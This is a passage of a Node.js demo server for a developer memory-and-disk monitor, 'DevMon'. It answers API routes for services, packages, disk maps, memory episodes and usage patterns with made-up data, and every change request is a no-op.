  '/api/log': () => '> shop-web@0.1.0 dev\n> next dev -p 3000\n\n  ▲ Next.js 15.1.0\n  - Local: http://localhost:3000\n\n ✓ Ready in 2.1s\n ○ Compiling /products ...\n ✓ Compiled /products in 3.4s\n',
};

http.createServer((req, res) => {
  const url = new URL(req.url, 'http://x');
  const send = (code, body, type = 'application/json') => { res.writeHead(code, { 'Content-Type': type, 'Cache-Control': 'no-store' }); res.end(typeof body === 'string' ? body : JSON.stringify(body)); };
  // Start asks first (step 3); "Start anyway" or "Stop … and start" go through
  if (req.method === 'POST' && url.pathname === '/api/service/start') { let raw = ''; req.on('data', (c) => { raw += c; }); req.on('end', () => {
    let b = {}; try { b = JSON.parse(raw || '{}'); } catch {}
    if (b.force || b.stopFirst) return send(200, { ok: true, msg: 'Demo mode: nothing was changed.' });
    send(200, { ok: false, confirm: { level: 'tight', fits: true,
    text: 'shop-api usually uses about 1.4 GB. Starting now would leave about 9% free (tight is below 25%), and macOS would start swapping or closing apps. Stopping admin (920 MB) first would leave about 20% free.',
    stop: [{ id: 'admin', name: 'admin', mb: 920 }] } }); }); return; }
  if (req.method === 'POST' && url.pathname === '/api/packages/duplicates') return send(200, { packages: 2140, extra: 690 * MB, top: [{ pkg: 'typescript@5.9.3', projects: 4, extra: 69 * MB }, { pkg: '@next/swc-darwin-arm64@15.1.0', projects: 2, extra: 48 * MB }, { pkg: 'lucide-react@0.562.0', projects: 2, extra: 44 * MB }, { pkg: 'esbuild@0.24.0', projects: 3, extra: 20 * MB }] });
  if (req.method === 'POST') return send(200, { ok: true, msg: 'Demo mode: nothing was changed.' });
  if (url.pathname === '/') return send(200, fs.readFileSync(PAGE, 'utf8'), 'text/html; charset=utf-8');
  if (url.pathname === '/api/stats') return send(200, stats());
  if (url.pathname === '/treemap.js') return send(200, fs.readFileSync(path.join(__dirname, '..', '..', 'lib', 'treemap.js'), 'utf8'), 'text/javascript; charset=utf-8');
  if (url.pathname === '/api/disk-map/places') return send(200, PLACES);
  if (url.pathname === '/api/security') return send(200, { ...demoSecurity(), files: demoFileScan(), incidents: (({ open, total, chain }) => ({ open, total, chainOk: chain.ok }))(demoIncidents()) });
  if (url.pathname === '/api/security/scan-files') return send(200, demoFileScan());
  if (url.pathname === '/api/security/incidents') return send(200, demoIncidents());
  if (url.pathname === '/api/packages') {
    const P = (label, size, days, manager, extra = {}) => ({ dir: `${H}/${label.slice(2)}`, path: `${H}/${label.slice(2)}/node_modules`, label, size, idleDays: days, lastUsed: Date.now() - days * 86400e3, manager, locks: manager ? [{ npm: 'package-lock.json', pnpm: 'pnpm-lock.yaml', yarn: 'yarn.lock' }[manager]] : [], restore: { npm: 'npm ci', pnpm: 'pnpm install', yarn: 'yarn install' }[manager] || 'npm install', restoreIn: null, hint: manager === 'npm' ? 'If npm ci says the lockfile is out of sync with package.json, run npm install instead.' : '', twoLocks: false, blocked: null, ...extra });
    const projects = [P('~/code/shop/web', 820 * MB, 0, 'npm', { blocked: 'Stop the dev server in ~/code/shop/web first; deleting its files while it runs can break it.' }), P('~/code/old-landing', 610 * MB, 210, 'npm'), P('~/code/shop/admin', 540 * MB, 3, 'pnpm'), P('~/Downloads/react-course', 470 * MB, 1300, 'npm', { twoLocks: true, locks: ['package-lock.json', 'yarn.lock'] }), P('~/code/blog', 260 * MB, 120, 'yarn')];
    const idle = projects.filter((p) => p.idleDays >= 90);
    return send(200, { projects, idle, idleSize: idle.reduce((a, p) => a + p.size, 0), total: projects.reduce((a, p) => a + p.size, 0), idleDays: 90, notMeasured: [] });
  }
  if (url.pathname === '/api/explain') return send(200, { warnFreePct: 15, episodes: [
    { from: Date.now() - 95 * MIN, to: Date.now() - 70 * MIN, minFree: 6, causes: [{ mb: 2500, text: 'shop-api started (+1.4 GB)' }, { mb: 1100, text: 'admin (Next.js) started (+1.1 GB, 3.1× its normal)' }, { mb: 1000, text: 'Claude Code grew +1 GB (to 2.5 GB)' }, { mb: 900, text: 'Google Chrome grew +900 MB (to 2.1 GB)' }],
      advice: ['Restart admin (Next.js): it was 3.1× its normal.', 'Type /compact in the biggest Claude session, or start a fresh one.', 'Start only the servers you need at a time: a work profile does it in one click.'], summary: 'shop-api started (+1.4 GB); admin (Next.js) started (+1.1 GB)' },
    { from: Date.now() - 20 * 3600e3, to: Date.now() - 19.8 * 3600e3, minFree: 11, causes: [{ mb: 1400, text: 'Google Chrome grew +1.4 GB (to 3.2 GB)' }], advice: ["Close browser tabs you aren't using."], summary: 'Google Chrome grew +1.4 GB (to 3.2 GB)' }] });
  if (url.pathname === '/api/patterns') return send(200, { days: 9, minDays: 3, keepDays: 14, totalRam: 16 * GB, unusual: [{ id: 'web', label: 'shop-web (Next.js)', rss: 2.6 * GB, normal: 1.38 * GB, days: 9 }],
    limits: [{ id: 'api', name: 'shop-api (Spring Boot)', current: 1024, mb: 1792, why: 'It used at most 1.4 GB (usually up to 1.3 GB) over the last 9 days; this leaves a quarter more room.' },
      { id: 'admin', name: 'admin (Next.js)', current: 1536, mb: 768, why: 'It used at most 590 MB (usually up to 540 MB) over the last 6 days; this leaves a quarter more room.' }],
    profiles: [{ services: ['admin', 'api'], names: ['shop-api (Spring Boot)', 'admin (Next.js)'], why: 'You ran them together on 4 days in the last two weeks.' }] });
  if (url.pathname === '/api/disk-map') {
    const root = url.searchParams.get('root');
    if (root && root !== H && root !== DRIVE) return send(200, { error: 'Demo mode: only the home folder and the Backup drive have made-up data.', root });
    const map = demoDiskMap(root || H), sub = url.searchParams.get('path');
    // DEMO_NO_FDA=1 shows what someone without Full Disk Access sees: the last map while it re-measures, minus protected folders
    if (NO_FDA && !root && !sub) Object.assign(map, { notMeasured: ['Desktop', 'Documents', 'Downloads', 'Library/Containers', 'Library/Group Containers', 'Library/Mobile Documents', 'Music', 'Pictures'], cached: true, refreshing: true, scannedAt: Date.now() - 4 * MIN });
    return send(200, sub ? { tree: findNode(map.tree, sub) || { name: path.basename(sub), path: sub, size: 0, children: [] } } : map);
  }
  if (url.pathname === '/api/disk-map/access') return send(200, { needed: NO_FDA, granted: !NO_FDA, launchd: true, app: null, addTo: 'node', brew: false, node: '/usr/local/bin/node', settingsUrl: 'x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles' });
  if (url.pathname === '/api/range') return send(200, range(url.searchParams.get('r')));
  if (url.pathname === '/api/history') {
    const now = Date.now();
    return send(200, { name: 'next-server (v15.1.0)', group: 'Next.js', growth: 31, samples: Array.from({ length: 120 }, (_, i) => [now - (119 - i) * 5000, (900 + i * 3.4 + 40 * Math.sin(i / 6)) * MB]) });
  }
  if (fixed[url.pathname]) { const v = fixed[url.pathname](); return send(200, v, typeof v === 'string' ? 'text/plain; charset=utf-8' : 'application/json'); }
  send(404, { ok: false, msg: 'not found' });
}).listen(PORT, '127.0.0.1', () => console.log(`DevMon demo (made-up data) → http://localhost:${PORT}`));
